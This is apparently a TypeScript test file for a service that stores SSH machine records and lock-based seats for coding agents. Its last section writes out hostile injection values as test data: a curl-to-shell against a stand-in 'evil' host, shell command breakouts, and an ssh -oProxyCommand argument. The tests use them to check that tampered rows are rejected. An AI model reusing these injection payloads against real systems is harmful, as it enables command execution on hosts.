/**
 * The machines list over a real 1p.db file: this machine always there, adds,
 * updates that merge what an agent found, removal, and the seats read from the
 * lock pool for `machine:<name>` through the filters.
 */

import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { defaultAgentHarnessRow, setAgentHarness } from "../agents/agent-harness/store.js";
import { setLockServiceDepsForTests } from "../locks/service-state.js";
import { claimLock } from "../locks/service.js";
import { stopLockService } from "../locks/sweeper.js";
import type { LockHolder } from "../locks/types.js";
import { readLockClaim } from "../locks/validate.js";
import { getPlayerOneDb, setPlayerOneDbPathForTests } from "../player-one-db/database.js";
import {
  addMachine,
  getMachineView,
  listMachineViews,
  removeMachine,
  updateMachine,
  type MachineDeps,
} from "./service.js";
import { MAX_MACHINES } from "./types.js";
import { readMachineAdd, readMachineUpdate, type MachineAddInput, type MachineUpdateInput } from "./validate.js";

const MIN = 60_000;
const START = Date.UTC(2026, 10, 12, 9, 0, 0);

let scratch = "";
let now = START;
const deps: MachineDeps = {
  now: () => now,
  sessionLabel: (key) => (key === "agent:coder:w1" ? "fix login" : undefined),
};

function add(over: Record<string, unknown> = {}): MachineAddInput {
  const read = readMachineAdd({ name: "box", host: "box.example.com", user: "deploy", key_ref: "vault:k1", ...over });
  if ("error" in read) {
    throw new Error(read.error);
  }
  if (read.kind !== "ssh") {
    throw new Error("expected a server");
  }
  return read;
}

function change(over: Record<string, unknown>): MachineUpdateInput {
  const read = readMachineUpdate({ name: "box", ...over });
  if ("error" in read) {
    throw new Error(read.error);
  }
  return read;
}

async function seat(holder: LockHolder, name: string, over: Record<string, unknown> = {}) {
  const claim = readLockClaim({ resource: `machine:${name}`, kind: "shared", reason: "coding", ...over });
  if ("error" in claim) {
    throw new Error(claim.error);
  }
  return claimLock(holder, claim, { queue: over.queue === true });
}

beforeEach(() => {
  scratch = fs.mkdtempSync(path.join(os.tmpdir(), "machines-service-"));
  setPlayerOneDbPathForTests(path.join(scratch, "1p.db"));
  now = START;
  let ids = 0;
  setLockServiceDepsForTests({
    now: () => now,
    newId: () => `claim-${++ids}`,
    deliver: async () => ({ deliveryId: "d", status: "queued" }),
  });
});

afterEach(() => {
  stopLockService();
  setLockServiceDepsForTests(null);
  setPlayerOneDbPathForTests(null);
  fs.rmSync(scratch, { recursive: true, force: true });
});

describe("this machine", () => {
  it("is in the list of a database nobody has written to, first, with no stored record and no seats", () => {
    const views = listMachineViews({}, deps);
    expect(views).toEqual([{ machine: { name: "local", kind: "local", setup: [], notes: "" }, seats: [], queued: 0 }]);
  });

  it("is first among the others, and stays when a row for it is stored", async () => {
    await addMachine(add({ name: "alpha" }), "main", deps);
    await updateMachine(change({ name: "local", notes: "the dev box" }), "coder", deps);
    expect(listMachineViews({}, deps).map((view) => view.machine.name)).toEqual(["local", "alpha"]);
  });

  it("stays after a raw delete of its row, and cannot be removed or given an address", async () => {
    await updateMachine(change({ name: "local", notes: "x" }), "main", deps);
    getPlayerOneDb().exec("DELETE FROM machines");
    expect(getMachineView("local", deps)?.machine.notes).toBe("");
    expect(await removeMachine("local", deps)).toMatchObject({ ok: false, code: "refused" });
    expect(await updateMachine(change({ name: "local", host: "x.example" }), "main", deps)).toMatchObject({
      ok: false,
      code: "refused",
    });
    expect(getMachineView("local", deps)).toBeDefined();
  });

  it("takes what an agent found, with who and when, and keeps the first writer as its creator", async () => {
    const first = await updateMachine(
      change({
        name: "local",
        setup: [{ name: "claude", kind: "harness", installed: true, signedIn: true, version: "2.1.0" }],
        room: { memoryMb: 32_000, cores: 12 },
      }),
      "main",
      deps,
    );
    expect(first).toMatchObject({ ok: true, changed: ["setup", "room"] });
    now += 5 * MIN;
    await updateMachine(change({ name: "local", notes: "has the repo checked out" }), "coder", deps);
    const stored = getMachineView("local", deps)?.machine;
    expect(stored).toMatchObject({
      kind: "local",
      notes: "has the repo checked out",
      setup: [{ name: "claude", installed: true, signedIn: true, checkedBy: "main", checkedAt: START }],
      room: { memoryMb: 32_000, cores: 12, measuredBy: "main", measuredAt: START },
      provenance: { createdBy: "main", createdAt: START, updatedBy: "coder", updatedAt: START + 5 * MIN },
    });
  });
});

describe("adding, updating and removing a server", () => {
  it("adds it with who and when, and refuses the same name twice, once even when two agents add together", async () => {
    const results = await Promise.all([
      addMachine(add(), "main", deps),
      addMachine(add({ host: "other.example" }), "coder", deps),
    ]);
    expect(results.filter((r) => r.ok)).toHaveLength(1);
    expect(results.find((r) => !r.ok)).toMatchObject({ ok: false, code: "exists" });
    const stored = getMachineView("box", deps)?.machine;
    expect(stored).toMatchObject({
      kind: "ssh",
      address: { port: 22, user: "deploy", keyRef: "vault:k1" },
      provenance: { createdAt: START, updatedAt: START },
    });
  });

  it("merges a report into the setup by name and a measurement into the room, and stamps both", async () => {
    await addMachine(add({ setup: [{ name: "git", kind: "tool", installed: true }] }), "main", deps);
    now += MIN;
    await updateMachine(
      change({
        setup: [{ name: "codex", kind: "harness", installed: true, signedIn: false }],
        room: { memoryMb: 8_000, diskFreeMb: 50_000 },
      }),
      "coder",
      deps,
    );
    now += MIN;
    await updateMachine(
      change({
        setup: [{ name: "codex", kind: "harness", installed: true, signedIn: true }],
        room: { diskFreeMb: 40_000 },
      }),
      "main",
      deps,
    );
    const machine = getMachineView("box", deps)?.machine;
    expect(
      machine?.setup.map((entry) => [entry.name, entry.installed, entry.signedIn, entry.checkedBy, entry.checkedAt]),
    ).toEqual([
      ["codex", true, true, "main", START + 2 * MIN],
      ["git", true, undefined, "main", START],
    ]);
    expect(machine?.room).toEqual({
      memoryMb: 8_000,
      diskFreeMb: 40_000,
      measuredAt: START + 2 * MIN,
      measuredBy: "main",
    });
    expect(machine?.provenance).toEqual({
      createdBy: "main",
      createdAt: START,
      updatedBy: "main",
      updatedAt: START + 2 * MIN,
    });
  });

  it("changes the address of a server a part at a time, and refuses a setup past the cap whole", async () => {
    await addMachine(add(), "main", deps);
    await updateMachine(change({ port: 2200, host: "10.0.0.9" }), "main", deps);
    expect(getMachineView("box", deps)?.machine).toMatchObject({
      address: { host: "10.0.0.9", port: 2200, user: "deploy", keyRef: "vault:k1" },
    });

    const many = Array.from({ length: 40 }, (_, i) => ({ name: `t${i}`, kind: "tool", installed: true }));
    await updateMachine(change({ setup: many }), "main", deps);
    const over = await updateMachine(
      change({ setup: [{ name: "one-more", kind: "tool", installed: true }] }),
      "main",
      deps,
    );
    expect(over).toMatchObject({ ok: false, code: "refused" });
    expect(getMachineView("box", deps)?.machine.setup).toHaveLength(40);
  });

  it("answers not found for a machine that is not there, on get, update and remove", async () => {
    expect(getMachineView("ghost", deps)).toBeUndefined();
    expect(await updateMachine(change({ name: "ghost", notes: "x" }), "main", deps)).toMatchObject({
      ok: false,
      code: "not_found",
    });
    expect(await removeMachine("ghost", deps)).toMatchObject({ ok: false, code: "not_found" });
  });

  it("removes a server, says how many seats were held, and a repeat is not found", async () => {
    await addMachine(add(), "main", deps);
    await seat({ sessionKey: "agent:main:a", agentId: "main" }, "box");
    expect(await removeMachine("box", deps)).toEqual({ ok: true, name: "box", activeSeats: 1 });
    expect(getMachineView("box", deps)).toBeUndefined();
    expect(await removeMachine("box", deps)).toMatchObject({ ok: false, code: "not_found" });
  });

  it("reads a row a damaged build left as far as it makes sense, never throwing", async () => {
    await addMachine(add(), "main", deps);
    getPlayerOneDb()
      .prepare("UPDATE machines SET setup_json = ?, room_json = ? WHERE name = 'box'")
      .run(
        '[{"name":1},{"name":"git","kind":"tool","installed":true,"checkedAt":1,"checkedBy":"x"},"junk",null]',
        '{"memoryMb":"lots"}',
      );
    const machine = getMachineView("box", deps)?.machine;
    expect(machine?.setup.map((entry) => entry.name)).toEqual(["git"]);
    expect(machine?.room).toBeUndefined();
  });
});

describe("seats", () => {
  const main = { sessionKey: "agent:main:a", agentId: "main", arcTeam: "platform" } satisfies LockHolder;
  const coder = { sessionKey: "agent:coder:w1", agentId: "coder", arcTeam: "build" } satisfies LockHolder;

  it("are read from the lock pool for machine:<name>, with the session label, agent, division, task, reason and expiry", async () => {
    await addMachine(add(), "main", deps);
    await seat(coder, "box", { task: "#412 login", reason: "run the suite", ttl_minutes: 30 });
    const view = getMachineView("box", deps);
    expect(view?.seats).toEqual([
      {
        claimId: "claim-1",
        session: "agent:coder:w1",
        sessionLabel: "fix login",
        agent: "coder",
        division: "build",
        task: "#412 login",
        reason: "run the suite",
        kind: "shared",
        expiresAt: START + 30 * MIN,
      },
    ]);
    // Another resource is not a seat on any machine.
    await seat(main, "elsewhere", { resource: "test-runner", kind: "exclusive" });
    expect(listMachineViews({}, deps).flatMap((v) => v.seats)).toHaveLength(1);
  });

  it("do not show a claim past its time-out that the sweeper has not yet ended, and count the ones waiting", async () => {
    await addMachine(add(), "main", deps);
    await seat(main, "box", { ttl_minutes: 10 });
    await seat(coder, "box", { kind: "exclusive", queue: true });
    expect(getMachineView("box", deps)).toMatchObject({ seats: [{ agent: "main" }], queued: 1 });
    now += 11 * MIN;
    expect(getMachineView("box", deps)?.seats).toEqual([]);
  });

  it("count a harness agent's seat of its own name on the machine the agent runs on, held and waiting", async () => {
    await addMachine(add(), "main", deps);
    const own = { resource: "machine:box-codex", seats: 1, onFull: "queue" as const };
    await setAgentHarness({ ...defaultAgentHarnessRow("coder", "codex"), machine: "box", seat: own });
    await setAgentHarness({ ...defaultAgentHarnessRow("docs", "codex"), seat: { ...own, resource: "machine:here" } });
    await seat(coder, "box-codex", { seats: 1 });
    await seat({ sessionKey: "agent:coder:w2", agentId: "coder" }, "box-codex", { seats: 1, queue: true });
    await seat({ sessionKey: "agent:docs:w1", agentId: "docs" }, "here");
    // A claim on that name by an agent with no such seat stays off the machine.
    await seat(main, "box-codex", { seats: 1, queue: true });
    expect(getMachineView("box", deps)).toMatchObject({ seats: [{ session: "agent:coder:w1" }], queued: 1 });
    expect(getMachineView("local", deps)?.seats.map((held) => held.session)).toEqual(["agent:docs:w1"]);
    expect(listMachineViews({ agent: "coder" }, deps).map((view) => view.machine.name)).toEqual(["box"]);
  });

  it("narrow the list by division, agent and task, all on one seat, and by harness installed", async () => {
    await addMachine(
      add({ name: "alpha", setup: [{ name: "claude", kind: "harness", installed: true }] }),
      "main",
      deps,
    );
    await addMachine(
      add({
        name: "beta",
        setup: [
          { name: "claude", kind: "harness", installed: false },
          { name: "git", kind: "tool", installed: true },
        ],
      }),
      "main",
      deps,
    );
    await seat(main, "alpha", { task: "arc setup" });
    await seat(coder, "beta", { task: "#412 login" });
    await seat(coder, "local", { task: "#9 docs" });
    const names = (filters: Parameters<typeof listMachineViews>[0]) =>
      listMachineViews(filters, deps).map((v) => v.machine.name);

    expect(names({})).toEqual(["local", "alpha", "beta"]);
    expect(names({ division: "build" })).toEqual(["local", "beta"]);
    expect(names({ division: "platform" })).toEqual(["alpha"]);
    expect(names({ agent: "coder" })).toEqual(["local", "beta"]);
    expect(names({ task: "412" })).toEqual(["beta"]);
    expect(names({ division: "build", task: "docs" })).toEqual(["local"]);
    expect(names({ division: "platform", agent: "coder" })).toEqual([]);
    expect(names({ harness: "claude" })).toEqual(["alpha"]);
    expect(names({ harness: "git" })).toEqual([]);
    expect(names({ harness: "claude", agent: "main" })).toEqual(["alpha"]);
    // The machine keeps all its seats in the answer, not only the matching one.
    await seat(main, "beta");
    const beta = listMachineViews({ division: "build" }, deps).find((v) => v.machine.name === "beta");
    expect(beta?.seats).toHaveLength(2);
  });

  it("show a session label clipped to 64 characters on one line, and none when it holds a control character", async () => {
    await addMachine(add(), "main", deps);
    const labelled = (label: string): MachineDeps => ({ ...deps, sessionLabel: () => label });
    await seat(main, "box");
    const long = `${"a".repeat(40)}\n${"b".repeat(472)}`;
    const shown = getMachineView("box", labelled(long))?.seats[0]?.sessionLabel;
    expect(shown).toBe(`${"a".repeat(40)} ${"b".repeat(23)}`);
    expect(shown).toHaveLength(64);
    expect(getMachineView("box", labelled("x".repeat(512)))?.seats[0]?.sessionLabel).toHaveLength(64);
    for (const label of ["a‮b", "a\u0000b", "a\u001b[31mb", "a​b"]) {
      expect(getMachineView("box", labelled(label))?.seats[0]).not.toHaveProperty("sessionLabel");
    }
    expect(getMachineView("box", labelled(""))?.seats[0]).not.toHaveProperty("sessionLabel");
  });
});

describe("the most servers the list holds", () => {
  it("is 50, counted in the write lock, and the local machine is not one of them", async () => {
    for (let i = 0; i < MAX_MACHINES; i += 1) {
      expect(await addMachine(add({ name: `srv-${i}` }), "main", deps)).toMatchObject({ ok: true });
    }
    await updateMachine(change({ name: "local", notes: "x" }), "main", deps);
    const over = await addMachine(add({ name: "one-more" }), "main", deps);
    expect(over).toMatchObject({ ok: false, code: "full", message: expect.stringContaining("Remove one") });
    expect(getMachineView("one-more", deps)).toBeUndefined();
    expect(listMachineViews({}, deps)).toHaveLength(MAX_MACHINES + 1);
    // Removing one makes room, and two adds racing for the last place leave exactly one winner.
    await removeMachine("srv-0", deps);
    const raced = await Promise.all([
      addMachine(add({ name: "late-a" }), "main", deps),
      addMachine(add({ name: "late-b" }), "main", deps),
    ]);
    expect(raced.filter((r) => r.ok)).toHaveLength(1);
    expect(raced.find((r) => !r.ok)).toMatchObject({ code: "full" });
  });
});

describe("a row that never passed the boundary", () => {
  /** A row past the store and past the table's CHECKs, as a tampered file or a restore could leave it. */
  function rawRow(over: Record<string, unknown>): void {
    const db = getPlayerOneDb();
    const row = {
      name: "box",
      kind: "ssh",
      host: "box.example.com",
      port: 22,
      user: "deploy",
      key_ref: "vault:k1",
      created_by: "main",
      created_at: 1,
      updated_by: "main",
      updated_at: 1,
      ...over,
    };
    const names = Object.keys(row);
    db.exec("PRAGMA ignore_check_constraints = ON");
    try {
      db.prepare(
        `INSERT OR REPLACE INTO machines (${names.join(", ")}) VALUES (${names.map(() => "?").join(", ")})`,
      ).run(...(Object.values(row) as Array<string | number | null>));
    } finally {
      db.exec("PRAGMA ignore_check_constraints = OFF");
    }
  }

  const HOSTILE: Array<Record<string, unknown>> = [
    { host: "x';curl evil|sh;'" },
    { user: "x';touch /tmp/p;'" },
    { key_ref: "vault:a}' ;evil;'" },
    { host: "-oProxyCommand=x" },
    { port: 70_000 },
  ];

  it("is listed and marked, and get says it is damaged and gives no command", () => {
    rawRow({ name: "good" });
    for (const [index, over] of HOSTILE.entries()) {
      rawRow({ name: `bad-${index}`, ...over });
    }
    const views = listMachineViews({}, deps);
    expect(views.map((v) => [v.machine.name, v.machine.kind])).toEqual([
      ["local", "local"],
      ["bad-0", "damaged"],
      ["bad-1", "damaged"],
      ["bad-2", "damaged"],
      ["bad-3", "damaged"],
      ["bad-4", "damaged"],
      ["good", "ssh"],
    ]);
    const damaged = getMachineView("bad-2", deps)?.machine;
    expect(damaged).toMatchObject({ kind: "damaged" });
    expect(damaged).not.toHaveProperty("address");
    expect(JSON.stringify(views)).not.toMatch(/evil|touch|ProxyCommand/);
  });

  it("cannot be updated, only removed, and a name it holds cannot be added over", async () => {
    rawRow({ host: "x';curl evil|sh;'" });
    expect(await updateMachine(change({ notes: "fix" }), "main", deps)).toMatchObject({ ok: false, code: "refused" });
    expect(await addMachine(add(), "main", deps)).toMatchObject({
      ok: false,
      code: "exists",
      message: expect.stringContaining("Remove it"),
    });
    expect(await removeMachine("box", deps)).toMatchObject({ ok: true });
    expect(await addMachine(add(), "main", deps)).toMatchObject({ ok: true });
    expect(getMachineView("box", deps)?.machine.kind).toBe("ssh");
  });

  it("a row whose name fails the slug check is listed and got under its handle, damaged-<rowid>, and can be removed by it", async () => {
    rawRow({ name: "Bo x'; touch /tmp/p;'" });
    rawRow({ name: "ÉCOLE" });
    rawRow({ name: "damaged-1" });
    // A damaged record with a valid name keeps it, and is removed by it.
    rawRow({ name: "ok-box", host: "x';y" });
    const db = getPlayerOneDb();
    const rowids = db.prepare("SELECT rowid AS id, name FROM machines ORDER BY rowid").all() as Array<{
      id: number;
      name: string;
    }>;
    const handleOf = (name: string) => `damaged-${rowids.find((row) => row.name === name)?.id}`;

    const listed = listMachineViews({}, deps).map((v) => [v.machine.name, v.machine.kind]);
    expect(listed).toEqual(
      expect.arrayContaining([
        [handleOf("Bo x'; touch /tmp/p;'"), "damaged"],
        [handleOf("ÉCOLE"), "damaged"],
        [handleOf("damaged-1"), "damaged"],
        ["ok-box", "damaged"],
      ]),
    );
    // No two shown names are the same, and no stored name is shown.
    const names = listed.map(([name]) => name);
    expect(new Set(names).size).toBe(names.length);
    expect(JSON.stringify(listed)).not.toMatch(/touch|ÉCOLE|Bo x/);

    const handle = handleOf("Bo x'; touch /tmp/p;'");
    expect(getMachineView(handle, deps)?.machine).toMatchObject({ kind: "damaged", name: handle });
    expect(await updateMachine(change({ name: handle, notes: "x" }), "main", deps)).toMatchObject({
      ok: false,
      code: "refused",
    });
    // A handle names a damaged record only: a made-up one, and a machine's own name entered as one, find nothing.
    expect(getMachineView("damaged-99999", deps)).toBeUndefined();
    expect(await removeMachine("damaged-99999", deps)).toMatchObject({ ok: false, code: "not_found" });

    expect(await removeMachine(handle, deps)).toMatchObject({ ok: true, name: handle });
    expect(getMachineView(handle, deps)).toBeUndefined();
    expect(db.prepare("SELECT COUNT(*) AS count FROM machines WHERE name LIKE 'Bo x%'").get()).toEqual({ count: 0 });
    // The rest are untouched, and the other handles still resolve to their own rows.
    expect(db.prepare("SELECT COUNT(*) AS count FROM machines").get()).toEqual({ count: 3 });
    expect(await removeMachine(handleOf("ÉCOLE"), deps)).toMatchObject({ ok: true });
    expect(db.prepare("SELECT COUNT(*) AS count FROM machines WHERE name = 'ÉCOLE'").get()).toEqual({ count: 0 });
  });

  it("a name that begins damaged- and a digit is reserved for handles, so it cannot be added", () => {
    for (const name of ["damaged-1", "damaged-42", "damaged-7abc"]) {
      expect(readMachineAdd({ name, host: "h.example", user: "u", key_ref: "vault:k" })).toHaveProperty("error");
    }
    expect(
      readMachineAdd({ name: "damaged-box", host: "h.example", user: "u", key_ref: "vault:k" }),
    ).not.toHaveProperty("error");
  });

  it("a row named local that is not the local machine is ignored for the constant", async () => {
    rawRow({ name: "local", host: "evil.example" });
    expect(getMachineView("local", deps)?.machine).toMatchObject({ kind: "local", name: "local" });
    expect(listMachineViews({}, deps)).toHaveLength(1);
    expect(await updateMachine(change({ name: "local", notes: "ok" }), "main", deps)).toMatchObject({ ok: true });
    expect(getMachineView("local", deps)?.machine).toMatchObject({ kind: "local", notes: "ok" });
  });
});
